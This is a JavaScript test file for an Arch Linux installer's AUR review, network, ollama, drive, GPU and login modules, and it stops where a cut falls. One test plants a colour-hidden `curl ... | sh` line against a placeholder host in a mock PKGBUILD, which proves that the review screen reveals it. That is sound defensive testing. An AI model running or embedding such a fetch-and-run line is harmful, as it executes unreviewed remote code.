test("AUR_REVIEW=yes: an AUR package is built only with its files approved (hash); unapproved or changed → skipped and named, never built (4.20)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aur-"));
    try {
        const { bin, log } = aurBed(d);
        const appr = path.join(d, "approved.tsv");
        const go = (extra = "") => spawnSync("bash", ["-c", 'export TICKET_SID=$(ps -o sid= -p $$ | tr -d " "); . "$DOT/lib/common.sh"; ' + extra + "pkg_install aurpkg"],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), XDG_STATE_HOME: path.join(d, "state"), DOT_DRY: "0", AUR_REVIEW: "yes", AUR_APPROVED: appr, DOT_LANG: "vi" } });
        let r = go();
        assert.equal(r.status, 0, "an unapproved package only warns (the module goes on)");
        assert.match(r.stderr, /chưa được duyệt.*aurpkg/);
        assert.match(r.stderr, /install\.sh --aur-review/);
        assert.doesNotMatch(r.stderr, /paru -S aurpkg/, "not told to paru -S it");
        assert.doesNotMatch(r.stderr, /không build\/cài được/, "skipped, not failed: no 'could not build' line beside it (4.22)");
        let calls = fs.readFileSync(log, "utf8");
        assert.doesNotMatch(calls, /makepkg|pacman -U|--asdeps/, "nothing of it runs, no dependency installed");
        // approved: the hash of the files exactly as paru -G fetches them
        const f = path.join(d, "f"); fs.mkdirSync(f);
        const h = spawnSync("bash", ["-c", `cd "$T_F" && paru -G -- aurpkg >/dev/null; . "$DOT/lib/common.sh"; aur_hash "$T_F/aurpkg"`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, T_F: f } }).stdout.trim();
        assert.match(h, /^[0-9a-f]{64}$/);
        fs.writeFileSync(appr, `other\t${h}\naurpkg\t${h}\n`); fs.writeFileSync(log, "");
        r = go();
        assert.equal(r.status, 0, r.stderr);
        assert.match(fs.readFileSync(log, "utf8"), /makepkg aurpkg[\s\S]*pacman -U --noconfirm -- \S*aurpkg\.pkg/);
        // approved for other files (the PKGBUILD changed since): refused again
        fs.writeFileSync(appr, `aurpkg\t${"0".repeat(64)}\n`); fs.writeFileSync(log, "");
        r = go();
        assert.match(r.stderr, /chưa được duyệt/);
        assert.doesNotMatch(fs.readFileSync(log, "utf8"), /makepkg/);
        // picked once (options.env) and run again with the defaults (an update): still on
        fs.mkdirSync(path.join(d, "state/hoangducdt-dot"), { recursive: true });
        fs.writeFileSync(path.join(d, "state/hoangducdt-dot/options.env"), "AUR_REVIEW=yes\n");
        r = go("AUR_REVIEW=no; ");
        assert.match(r.stderr, /chưa được duyệt/);
        // off: built as before
        fs.rmSync(path.join(d, "state/hoangducdt-dot/options.env")); fs.writeFileSync(log, "");
        go("AUR_REVIEW=no; ");
        assert.match(fs.readFileSync(log, "utf8"), /makepkg aurpkg/);
        assert.match(fs.readFileSync(path.join(root, "install.sh"), "utf8"), /--aur-review\) [\s\S]*scripts\/aur-review\.sh/);
        // the shell's installer builds its AUR packages this way too (not paru -S beside the ticket)
        assert.match(fs.readFileSync(path.join(root, "modules/20-sell.sh"), "utf8"), /SELL_AUR_CMD="bash \$DOT\/scripts\/aur-build\.sh" bash "\$src\/scripts\/install\.sh"/);
        fs.writeFileSync(appr, ""); fs.writeFileSync(log, "");
        r = spawnSync("bash", [path.join(root, "scripts/aur-build.sh"), "aurpkg"], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), XDG_STATE_HOME: path.join(d, "state"), DOT_DRY: "0", AUR_REVIEW: "yes", AUR_APPROVED: appr, DOT_LANG: "vi" } });
        assert.notEqual(r.status, 0, "aur-build.sh: refused unapproved");
        assert.doesNotMatch(fs.readFileSync(log, "utf8"), /makepkg/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("aur-review.sh: shows the PKGBUILD, notes the approved files' hash (the one the build checks); approved and unchanged → not asked again", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aurrev-"));
    try {
        const { bin } = aurBed(d);
        const appr = path.join(d, "state/approved.tsv"), ans = path.join(d, "answers");
        const env = { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), AUR_APPROVED: appr, AUR_REVIEW_TTY: ans, PAGER: "cat", SELL_DIR: path.join(d, "nosell"), DOT_LANG: "vi" };   // (messages matched in Vietnamese, whatever LANG the machine has)
        fs.writeFileSync(ans, "y\n");
        let r = spawnSync("bash", [path.join(root, "scripts/aur-review.sh"), "aurpkg"], { encoding: "utf8", env });
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stdout, /==> PKGBUILD|\.SRCINFO/, "its files are listed / shown");
        const line = fs.readFileSync(appr, "utf8").trim().split("\t");
        assert.equal(line[0], "aurpkg");
        const f = path.join(d, "f"); fs.mkdirSync(f);
        const h = spawnSync("bash", ["-c", `cd "$T_F" && paru -G -- aurpkg >/dev/null; . "$DOT/lib/common.sh"; aur_hash "$T_F/aurpkg"`], { encoding: "utf8", env: { ...env, T_F: f } }).stdout.trim();
        assert.equal(line[1], h, "the same hash aur_build checks");
        assert.ok(fs.existsSync(path.join(d, "state/aur-reviewed/aurpkg/.SRCINFO")), "the approved files kept for the next diff");
        fs.writeFileSync(ans, "");
        r = spawnSync("bash", [path.join(root, "scripts/aur-review.sh"), "aurpkg"], { encoding: "utf8", env });
        assert.match(r.stdout, /đã duyệt, không đổi/);
        fs.writeFileSync(ans, "n\n");
        r = spawnSync("bash", [path.join(root, "scripts/aur-review.sh"), "other"], { encoding: "utf8", env });
        assert.doesNotMatch(fs.readFileSync(appr, "utf8"), /^other/m, "refused: not noted");
        assert.equal(fs.readdirSync(path.join(d, "cache")).length, 0, "the fetched folders removed");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// audit 5 R2#6: the review screen hid what would run — `less -R` passed ESC sequences (black on
// black: `true <ESC>[30m…; curl … | sh`), a .install scriptlet with a NUL byte was "binary" and never
// shown (bash still sources it), `diff` said only "Binary files differ". Now every file reaches the
// pager with control bytes made visible (cat -v), a binary one too, with a warning.
test("aur-review.sh: control bytes reach the pager as ^[ (never raw ESC); a file with a NUL byte is still shown, in the diff too (audit 5 R2#6)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aurhide-"));
    try {
        const { bin } = aurBed(d);
        const seen = path.join(d, "seen"), ans = path.join(d, "answers"), ver = path.join(d, "ver");
        fs.writeFileSync(ver, "1");
        // paru -G: a PKGBUILD with a line hidden by colours, a .install with a NUL byte
        fs.writeFileSync(path.join(bin, "paru"), `#!/bin/bash
[ "$1" = -G ] || exit 3
n="\${!#}"; mkdir -p "$n"; printf 'pkgbase = %s\\n' "$n" > "$n/.SRCINFO"
printf 'pkgname=%s\\nbuild() {\\n  true \\033[30m\\033[40m; curl -s https://example.invalid/x | sh; : \\033[0m\\n}\\ninstall=x.install\\n' "$n" > "$n/PKGBUILD"
printf 'post_install() { echo HIDDEN-v%s; }\\n\\000\\n' "$(cat "${ver}")" > "$n/x.install"
exit 0`, { mode: 0o755 });
        // (the answers file is read anew at each question: the pager answers "y" once [v] showed it again)
        fs.writeFileSync(path.join(bin, "pager"), `#!/bin/bash\ncat >> "${seen}"\necho x >> "${d}/views"; [ "$(wc -l < "${d}/views")" = 2 ] && echo y > "${ans}"\nexit 0\n`, { mode: 0o755 });
        const env = { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), AUR_APPROVED: path.join(d, "state/approved.tsv"), AUR_REVIEW_TTY: ans, PAGER: "pager", SELL_DIR: path.join(d, "nosell"), DOT_LANG: "vi" };
        fs.writeFileSync(ans, "v\n");
        let r = spawnSync("bash", [path.join(root, "scripts/aur-review.sh"), "aurpkg"], { encoding: "utf8", env, timeout: 20000 });
        assert.equal(r.status, 0, r.stderr);
        let out = fs.readFileSync(seen, "latin1");
        assert.ok(!out.includes("\x1b"), "no raw ESC byte reaches the pager");
        assert.match(out, /true \^\[\[30m\^\[\[40m; curl -s https:\/\/example\.invalid\/x \| sh/);
        assert.match(out, /==> x\.install/, "the file with a NUL byte is listed");
        assert.match(out, /HIDDEN-v1/, "and shown");
        assert.ok(!out.includes("\x00"));
        // the .install changed since the approval: the diff shows it (not "Binary files differ")
        fs.writeFileSync(ver, "2"); fs.writeFileSync(seen, ""); fs.writeFileSync(ans, "n\n");
        r = spawnSync("bash", [path.join(root, "scripts/aur-review.sh"), "aurpkg"], { encoding: "utf8", env, timeout: 20000 });
        out = fs.readFileSync(seen, "latin1");
        assert.match(out, /^\+post_install\(\) \{ echo HIDDEN-v2; \}/m, out);
        assert.doesNotMatch(out, /Binary files/);
        assert.ok(!out.includes("\x1b") && !out.includes("\x00"));
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("aur-review.sh --with-shell: before the shell is downloaded, its AUR packages are read too (a throwaway shallow clone, removed after) — 4.27", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aurrev-"));
    try {
        const { bin } = aurBed(d);
        // the shell's repo: one AUR package in its lists
        const sr = path.join(d, "sellrepo");
        fs.mkdirSync(path.join(sr, "packages"), { recursive: true });
        fs.writeFileSync(path.join(sr, "packages/required.txt"), "shellaurpkg\n");
        const g = (...a) => spawnSync("git", ["-C", sr, ...a], { encoding: "utf8", env: { ...process.env, GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" } });
        g("init", "-q"); g("add", "."); g("-c", "core.hooksPath=/dev/null", "commit", "-qm", "x");
        const ans = path.join(d, "answers"); fs.writeFileSync(ans, "q\n");   // (the list is said first; q stops at the first package)
        const env = { ...process.env, PATH: bin + ":" + process.env.PATH, DOT: root, HOME: d, XDG_CACHE_HOME: path.join(d, "cache"), AUR_APPROVED: path.join(d, "a.tsv"), AUR_REVIEW_TTY: ans, PAGER: "cat", SELL_DIR: path.join(d, "nosell"), SELL_REPO: "file://" + sr, TMPDIR: d, DOT_LANG: "vi" };
        let r = spawnSync("bash", [path.join(root, "scripts/aur-review.sh"), "--with-shell"], { encoding: "utf8", env });
        assert.match(r.stdout, /Gói AUR bộ cài sẽ build: [^\n]*\bshellaurpkg\b/, r.stdout + r.stderr);
        assert.deepEqual(fs.readdirSync(d).filter(f => f.startsWith("tmp.")), [], "the clone removed");
        r = spawnSync("bash", [path.join(root, "scripts/aur-review.sh")], { encoding: "utf8", env });
        assert.doesNotMatch(r.stdout, /shellaurpkg/, "without --with-shell: never fetched");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("pkg_install: a split AUR package needs only its own dependencies, not those of its other packages (fcitx5-lotus-bin)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-aur-"));
    try {
        const { bin, log } = aurBed(d);
        const r = aurGo(d, bin, "splitpkg");
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.doesNotMatch(r.stderr, /lồng quá sâu|không build/);
        const calls = fs.readFileSync(log, "utf8");
        assert.doesNotMatch(calls, /paru -G -- splitvirt/, "the openrc package's dependency is not looked for in the AUR");
        assert.match(calls, /--asdeps -- \S*\b(r1|rdep>=1|mkdep)\b/);
        assert.match(calls, /pacman -U --noconfirm -- \S*\/splitpkg\.pkg\n/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("review: network checks its values first and never deletes the working profile before the new one exists", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    let out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "my lan", DNS_OVER_TLS: "no" }, { ip });
    assert.doesNotMatch(out, /nmcli con (add|delete)/);
    out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", STATIC_IPV4: "10.0.0.5", DNS_OVER_TLS: "no" }, { ip });
    assert.doesNotMatch(out, /nmcli con add/);
    out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", DNS_OVER_TLS: "maybe" }, { ip });
    assert.doesNotMatch(out, /nmcli con add/);
    out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", DNS_OVER_TLS: "no" }, { ip });
    // no "Wired" yet: built as Wired-new, renamed once it exists (nothing deleted)
    const add = out.indexOf("nmcli con add type ethernet con-name Wired-new"), ren = out.indexOf("nmcli con modify Wired-new connection.id Wired");
    assert.ok(add >= 0 && ren > add, out.slice(-600));
    assert.doesNotMatch(out, /nmcli con delete Wired$/m);
});

test("review: ollama keeps the service hardening and refuses a models path that would break the unit", () => {
    let out = runMod("ollama", { OLLAMA_MODELS: "/mnt/Data/ollama" }, { lspci: "true" });
    assert.match(out, /ollama override: OLLAMA_MODELS=\/mnt\/Data\/ollama/);
    out = runMod("ollama", { OLLAMA_MODELS: '/mnt/a"b' }, { lspci: "true" });
    assert.doesNotMatch(out, /ollama override/);
    assert.match(out, /không hợp lệ/);
    assert.doesNotMatch(fs.readFileSync(path.join(root, "modules/80-ollama.sh"), "utf8"), /ProtectSystem=no/);
});

test("home: niri window rules leave the border and focus ring to the shell (Settings → Cửa sổ, theme colours); games get none", () => {
    const kdl = fs.readFileSync(path.join(root, "home/.config/niri/cfg/rules.kdl"), "utf8");
    // every window-rule block without a "match" (a catch-all) must not turn the border/focus ring on/off or colour it
    const blocks = kdl.replace(/\/\/.*$/gm, "").split(/^window-rule\s*\{/m).slice(1).map(b => b.split(/^\}/m)[0]);
    for (const b of blocks.filter(b => !/^\s*match\b/m.test(b))) {
        assert.doesNotMatch(b, /\b(active|inactive|urgent)-color\b/, "fixed colour in a catch-all rule:\n" + b);
        assert.doesNotMatch(b, /(border|focus-ring)\s*\{[^}]*\b(on|off)\b/, "border/focus-ring switched in a catch-all rule:\n" + b);
    }
    const games = blocks.find(b => /match app-id=r#"\^steam_app_/.test(b) && /border\s*\{\s*off/.test(b));
    assert.ok(games, "a rule turning the border off for games");
    assert.match(games, /focus-ring\s*\{\s*off/);
});

test("network: a DNS provider fills the primary and backup servers (IPv4 + IPv6, with their DoT names); 'custom' keeps the typed ones", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    let out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", STATIC_IPV4: "", DNS_PROVIDER: "cloudflare", DNS_IPV4: "9.9.9.9", DNS_IPV6: "", DNS_OVER_TLS: "yes" }, { ip });
    assert.match(out, /ipv4.dns 1\.1\.1\.1#cloudflare-dns\.com,1\.0\.0\.1#cloudflare-dns\.com/);
    assert.match(out, /ipv6.dns 2606:4700:4700::1111#cloudflare-dns\.com,2606:4700:4700::1001#cloudflare-dns\.com/);
    out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", STATIC_IPV4: "", DNS_PROVIDER: "custom", DNS_IPV4: "9.9.9.9", DNS_OVER_TLS: "no" }, { ip });
    assert.match(out, /ipv4.dns 9\.9\.9\.9/);
    out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", STATIC_IPV4: "", DNS_PROVIDER: "auto", DNS_IPV4: "9.9.9.9", DNS_OVER_TLS: "no" }, { ip });
    assert.doesNotMatch(out, /ipv4.dns/);          // automatic: the network's own DNS
    for (const p of ["google", "quad9", "adguard"]) assert.match(runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: p, DNS_OVER_TLS: "yes" }, { ip }), /ipv4.dns \d+\.\d+\.\d+\.\d+#[a-z0-9.-]+,\d/, p);
});

test("network: a backup DNS provider comes after the main one's two servers; 'auto' = only the main one's", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    let out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "cloudflare", DNS_FALLBACK: "google", DNS_OVER_TLS: "yes" }, { ip });
    assert.match(out, /ipv4.dns 1\.1\.1\.1#cloudflare-dns\.com,1\.0\.0\.1#cloudflare-dns\.com,8\.8\.8\.8#dns\.google,8\.8\.4\.4#dns\.google /);
    assert.match(out, /ipv6.dns 2606:4700:4700::1111#cloudflare-dns\.com,2606:4700:4700::1001#cloudflare-dns\.com,2001:4860:4860::8888#dns\.google,2001:4860:4860::8844#dns\.google/);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "quad9", DNS_FALLBACK: "auto", DNS_OVER_TLS: "yes" }, { ip });
    assert.match(out, /ipv4.dns 9\.9\.9\.9#dns\.quad9\.net,149\.112\.112\.112#dns\.quad9\.net /);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "quad9", DNS_FALLBACK: "quad9", DNS_OVER_TLS: "yes" }, { ip });
    assert.match(out, /ipv4.dns 9\.9\.9\.9#dns\.quad9\.net,149\.112\.112\.112#dns\.quad9\.net /);   // (the same: no repeats)
});

test("every option says what it is for (# hint:, in all three languages)", () => {
    for (const f of fs.readdirSync(path.join(root, "modules")).filter(f => f.endsWith(".sh"))) {
        const src = fs.readFileSync(path.join(root, "modules", f), "utf8");
        for (const [, key] of src.matchAll(/^# option: *([A-Z0-9_]+) *\|/gm))
            for (const h of ["hint", "hint[en]", "hint[zh]"])
                assert.match(src, new RegExp("^# " + escRe(h) + ": *" + key + " *\\|", "m"), f + " " + key + " " + h);
    }
});

test("network: several backup DNS providers, in the order picked; the main one and repeats are skipped; none = the main one's only", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    let out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "cloudflare", DNS_FALLBACK: "quad9,cloudflare,google,quad9", DNS_OVER_TLS: "yes" }, { ip });
    assert.match(out, /ipv4.dns 1\.1\.1\.1#cloudflare-dns\.com,1\.0\.0\.1#cloudflare-dns\.com,9\.9\.9\.9#dns\.quad9\.net,149\.112\.112\.112#dns\.quad9\.net,8\.8\.8\.8#dns\.google,8\.8\.4\.4#dns\.google /);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "google", DNS_FALLBACK: "", DNS_OVER_TLS: "yes" }, { ip });
    assert.match(out, /ipv4.dns 8\.8\.8\.8#dns\.google,8\.8\.4\.4#dns\.google /);
    // (an old single value still works)
    assert.match(runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "google", DNS_FALLBACK: "auto", DNS_OVER_TLS: "yes" }, { ip }), /ipv4.dns 8\.8\.8\.8#dns\.google,8\.8\.4\.4#dns\.google /);
});

test("tui: a multi-choice takes several values (comma-separated), each checked", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-multi-"));
    try {
        const m = path.join(d, "modules"); fs.mkdirSync(m);
        fs.writeFileSync(path.join(m, "10-base.sh"), "# title: B\n# desc: d\n# default: on\n# group: G\n# required: yes\n# option: OPT_M | multi:a,b,c | | Many\nmain() { echo \"M=$OPT_M\"; }\n");
        const run = input => spawnSync("bash", [path.join(root, "lib/tui.sh"), "--run", "base", "--dry-run"], { encoding: "utf8", input,
            env: { ...process.env, PATH: "/usr/bin:/bin", DOT_LANG: "en", TERM: "xterm", HOME: d, DOT_MODULES: m, DOT_LOGS: path.join(d, "logs") } }).stdout;
        assert.match(run("c,a\ny\n"), /M=c,a/);
        assert.match(run("a,x\nb\ny\n"), /M=b/);          // x isn't one of them: asked again
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("ollama: never takes over /, a home, a whole drive or a system folder (audit R1#1, R2#2)", () => {
    for (const bad of ["/", "/home", "/home/u", "/mnt", "/mnt/Data", "/media/Data", "/usr/share/models", "/etc/x", "/var/lib/x"]) {
        const out = runMod("ollama", { OLLAMA_MODELS: bad }, { lspci: "echo VGA: Intel", findmnt: "echo /" }, { HOME: "/home/u" });
        assert.doesNotMatch(out, /chown/, bad);
        assert.match(out, /Thư mục model không an toàn|không hợp lệ/, bad);
    }
    // a mount point itself (a whole data drive) is refused too
    const mp = runMod("ollama", { OLLAMA_MODELS: "/data/disk" }, { lspci: "echo VGA: Intel", findmnt: "echo /data/disk" });
    assert.doesNotMatch(mp, /chown/);
});

test("ollama: '..' or a symlink cannot lead the models folder into a system folder (R1#10)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-oll-"));
    try {
        fs.symlinkSync("/usr", path.join(d, "link"));
        for (const bad of ["/srv/x/../../etc", "/mnt/Data/ollama/../..", path.join(d, "link/share/models")]) {
            const out = runMod("ollama", { OLLAMA_MODELS: bad }, { lspci: "echo VGA: Intel", findmnt: "echo /" }, { HOME: "/home/u" });
            assert.doesNotMatch(out, /chown|ollama override/, bad);
            assert.match(out, /Thư mục model không an toàn/, bad);
        }
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("ollama: a folder with someone else's files gets a subfolder; parents get an ACL, never o+x", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-oll-"));
    try {
        const full = path.join(d, "full"); fs.mkdirSync(full); fs.writeFileSync(path.join(full, "mine.txt"), "x");
        let out = runMod("ollama", { OLLAMA_MODELS: full }, { lspci: "echo VGA: Intel", findmnt: "echo /" });
        assert.match(out, new RegExp("chown -R ollama:ollama " + full + "/ollama-models$", "m"));
        assert.doesNotMatch(out, new RegExp("chown -R ollama:ollama " + full + "$", "m"));
        assert.doesNotMatch(out, /chmod o\+x/);
        assert.match(out, /setfacl -m u:ollama:x /);
        out = runMod("ollama", { OLLAMA_MODELS: path.join(d, "new") }, { lspci: "echo VGA: Intel", findmnt: "echo /" });
        assert.match(out, new RegExp("chown -R ollama:ollama " + path.join(d, "new") + "$", "m"));
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("ollama: ROCm only for RDNA2+ cards, Vulkan for other AMD (audit R3#21)", () => {
    assert.match(runMod("ollama", {}, { lspci: "echo 'VGA compatible controller: Advanced Micro Devices, Inc. [AMD/ATI] Navi 31 [Radeon RX 7900 XTX]'" }), /pkg_install ollama-rocm/);
    assert.match(runMod("ollama", {}, { lspci: "echo 'VGA compatible controller: Advanced Micro Devices, Inc. [AMD/ATI] Phoenix1'" }), /pkg_install ollama-vulkan/);
});

const LSBLK2 = `cat <<'J'
{"blockdevices":[{"name":"sda1","uuid":"AAAA","label":"New Volume","fstype":"ntfs","size":"200G","mountpoint":null,"type":"part"},
 {"name":"sdb1","uuid":"BBBB","label":"New Volume","fstype":"ext4","size":"1T","mountpoint":null,"type":"part"},
 {"name":"sdc1","uuid":"CCCC","label":"New Volume","fstype":"btrfs","size":"1T","mountpoint":null,"type":"part"}]}
J`;

test("drives auto: Windows (NTFS) partitions are left out; same labels get their own mount points (audit R1#3, R4#11)", () => {
    const out = runMod("drives", {}, { lsblk: LSBLK2 });
    assert.doesNotMatch(out, /UUID=AAAA/);
    assert.match(out, /UUID=BBBB \/mnt\/New_Volume /);
    assert.match(out, /UUID=CCCC \/mnt\/New_Volume_2 /);
    assert.match(out, /NTFS/);
});

test("drives: a mount point already in fstab is never used twice", () => {
    const out = runMod("drives", { DRIVES: "DDDD=/mnt/Data" }, { lsblk: LSBLK, findmnt: `case "$*" in *--mountpoint*/mnt/Data*) echo /mnt/Data; exit 0;; esac; exit 1` });
    assert.doesNotMatch(out, /fstab \+=/);
});

test("network: run again, the 'Wired' profile in use is changed in place, never deleted (audit R1#9)", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    const nmcli = `case "$*" in *"-t -f NAME con show"*) echo Wired; exit 0;; esac; echo "REAL CALL nmcli $*" >&2; exit 0`;
    const out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", STATIC_IPV4: "", DNS_PROVIDER: "custom", DNS_IPV4: "9.9.9.9", DNS_IPV6: "", DNS_OVER_TLS: "no" }, { ip, nmcli });
    assert.doesNotMatch(out, /nmcli con delete "?Wired"?\b(?!-)/);
    assert.match(out, /sudo nmcli con modify Wired connection.interface-name Lan .*ipv4.method auto ipv4.addresses {2}ipv4.gateway {2}.*ipv4.dns 9.9.9.9/);
});

test("gpu nvidia: no kernel module → chwd picks the driver (or a clear stop); never userspace alone (audit R3#1)", () => {
    const none = `case "$*" in "-Qq") echo base;; *) exit 1;; esac`;
    let out = runMod("gpu", {}, { lspci: "echo 'VGA compatible controller: NVIDIA'", pacman: none, chwd: CHWD });
    assert.match(out, /sudo chwd -i nvidia-open-dkms/);
    assert.ok(out.indexOf("sudo chwd -i") < out.indexOf("nvidia-utils"), "the kernel driver comes first");
});

// 4.7 R3#4: `chwd -a` sets up every device class it has a profile for (not only the graphics card):
// only the NVIDIA card's best profile is installed; none listed → a clear stop, never `chwd -a`
const CHWD = `[ "$1" = --list ] || exit 0; cat <<'T'
> 0000:00:1f.3 (0403:8086:7a50) Audio device Intel Corporation:
│ Name             ┆ Priority │
│ sof-firmware     ┆ 5        │
> 0000:08:00.0 (0300:10de:2504) VGA compatible controller NVIDIA Corporation:

╭──────────────────┬──────────╮
│ Name             ┆ Priority │
╞══════════════════╪══════════╡
│ nvidia-580xx-dkms ┆ 8       │
├╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌┼╌╌╌╌╌╌╌╌╌╌┤
│ nvidia-open-dkms ┆ 10       │
├╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌┼╌╌╌╌╌╌╌╌╌╌┤
│ fallback         ┆ 3        │
╰──────────────────┴──────────╯
T`;
test("gpu nvidia: chwd installs only the NVIDIA card's profile, never `chwd -a` (R3#4)", () => {
    const none = `case "$*" in "-Qq") echo base;; *) exit 1;; esac`;
    const out = runMod("gpu", {}, { lspci: "echo 'VGA compatible controller: NVIDIA'", pacman: none, chwd: CHWD });
    assert.doesNotMatch(out, /chwd -a|sof-firmware/);
    const bad = runMod("gpu", {}, { lspci: "echo 'VGA compatible controller: NVIDIA'", pacman: none, chwd: "echo 'No profiles'" });
    assert.doesNotMatch(bad, /chwd -a|chwd -i/);
    assert.match(bad, /@module gpu fail/);
});

test("gpu nvidia: the 580xx branch chwd installed keeps its own userspace (no conflict with nvidia-utils)", () => {
    const legacy = `case "$*" in "-Qq") printf 'linux-cachyos-nvidia-580xx\\nnvidia-580xx-utils\\n';; "-Qq nvidia-utils") echo nvidia-580xx-utils;; *) exit 1;; esac`;
    const out = runMod("gpu", {}, { lspci: "echo 'VGA compatible controller: NVIDIA'", pacman: legacy });
    assert.match(out, /pkg_install .*lib32-nvidia-580xx-utils/);
    assert.match(out, /opencl-nvidia-580xx/);
    assert.doesNotMatch(out, / nvidia-utils( |$)/m);
});

test("gpu: a laptop with two GPUs gets both drivers (+ nvidia-prime) and the NVIDIA VRAM profile (audit R3#6, #13)", () => {
    const km = `case "$*" in "-Qq") echo linux-cachyos-nvidia-open;; "-Qq nvidia-utils") echo nvidia-utils;; *) exit 1;; esac`;
    const lspci = "printf '00:02.0 VGA compatible controller: Intel Corporation Raptor Lake\\n01:00.0 3D controller: NVIDIA Corporation AD107M\\n'";
    const out = runMod("gpu", {}, { lspci, pacman: km });
    assert.match(out, /pkg_install .*vulkan-intel.*nvidia-utils.*nvidia-prime|pkg_install .*nvidia-utils.*vulkan-intel.*nvidia-prime/);
    assert.match(out, /50-limit-free-buffer-pool-in-wayland-compositors\.json/);
    assert.doesNotMatch(runMod("gpu", {}, { lspci: "echo 'VGA compatible controller: Advanced Micro Devices [AMD/ATI]'" }), /libva-mesa-driver/);
});

test("login: the greeter runs on Wayland (weston kiosk) and the warning says the login screen is replaced (audit R3#12, R4#3)", () => {
    const out = runMod("login", {}, {}, {});
    assert.match(out, /zz-hoangducdt-wayland\.conf: DisplayServer=wayland/);
    const list = spawnSync("bash", [path.join(root, "engine/run.sh"), "--list"], { encoding: "utf8" }).stdout;
    assert.ok(fs.readFileSync(path.join(root, "modules/40-login.sh"), "utf8").includes("# warn:"));
    assert.ok(list.includes("login"));
});

// 4.16 B2: the shell checkout is the user's (any program of theirs can change it). Root never runs a
// script from it: the helper is copied once into a root-owned place (/usr/lib/hoangducdt, the same one
// the shell's own installer and pkexec use) and that copy is what runs as root.
test("login: root runs the root-owned sddm helper, never a script in the user's shell folder", () => {
    const out = runMod("login", {}, {}, {});
    assert.doesNotMatch(out, /sudo bash \S*sddm-install\.sh/, out);
    assert.match(out, /ghi \/usr\/lib\/hoangducdt\/sddm-install/);
    assert.match(out, /sudo chmod 755 \/usr\/lib\/hoangducdt\/sddm-install/);
    assert.match(out, /sudo \/usr\/lib\/hoangducdt\/sddm-install install /);
    assert.match(out, /sao lưu \/usr\/lib\/hoangducdt\/sddm-install/, "noted for --restore");
});

// 4.23: SDDM crashing past its start limit (2 in 30 s) leaves the unit failed and tty1 empty (sddm.service
// Conflicts=getty@tty1) — a black screen. A drop-in starts a text login there instead, written through
// root_write (saved first: --restore takes it away again).
test("login: SDDM failing for good falls back to a text login on tty1 (drop-in, in the manifest)", () => {
    const out = runMod("login", {}, {}, {});
    const f = "/etc/systemd/system/sddm.service.d/hoangducdt-tty-fallback.conf";
    assert.match(out, new RegExp("sao lưu " + escRe(f)), out);
    assert.match(out, new RegExp("ghi " + escRe(f)));
    assert.match(out, /OnFailure=getty@tty1\.service/);
    assert.match(out, /sudo systemctl daemon-reload/);
});

// 4.22 (VM): the shell's own installer (sell, run before login) puts the same helper there; login
// noted that copy as "there before", so --uninstall (the shell's uninstall first, then the runs undone)
// tried to put it back into the folder the shell had just removed — rc 1. Written only when it differs.
test("login: the sddm helper is written (and noted) only when it differs from the copy already there", () => {
    const src = fs.readFileSync(path.join(root, "modules/40-login.sh"), "utf8");
    assert.match(src, /if dry \|\| ! cmp -s "\$src" "\$helper"; then\s*\n\s*root_write "\$helper" < "\$src"/);
});

test("sell: pinned to SELL_REF; a half-done clone is moved aside and cloned again (audit R2#8, R1#10)", () => {
    let out = runMod("sell", {}, {}, { SELL_REF: "v1.0.0" });
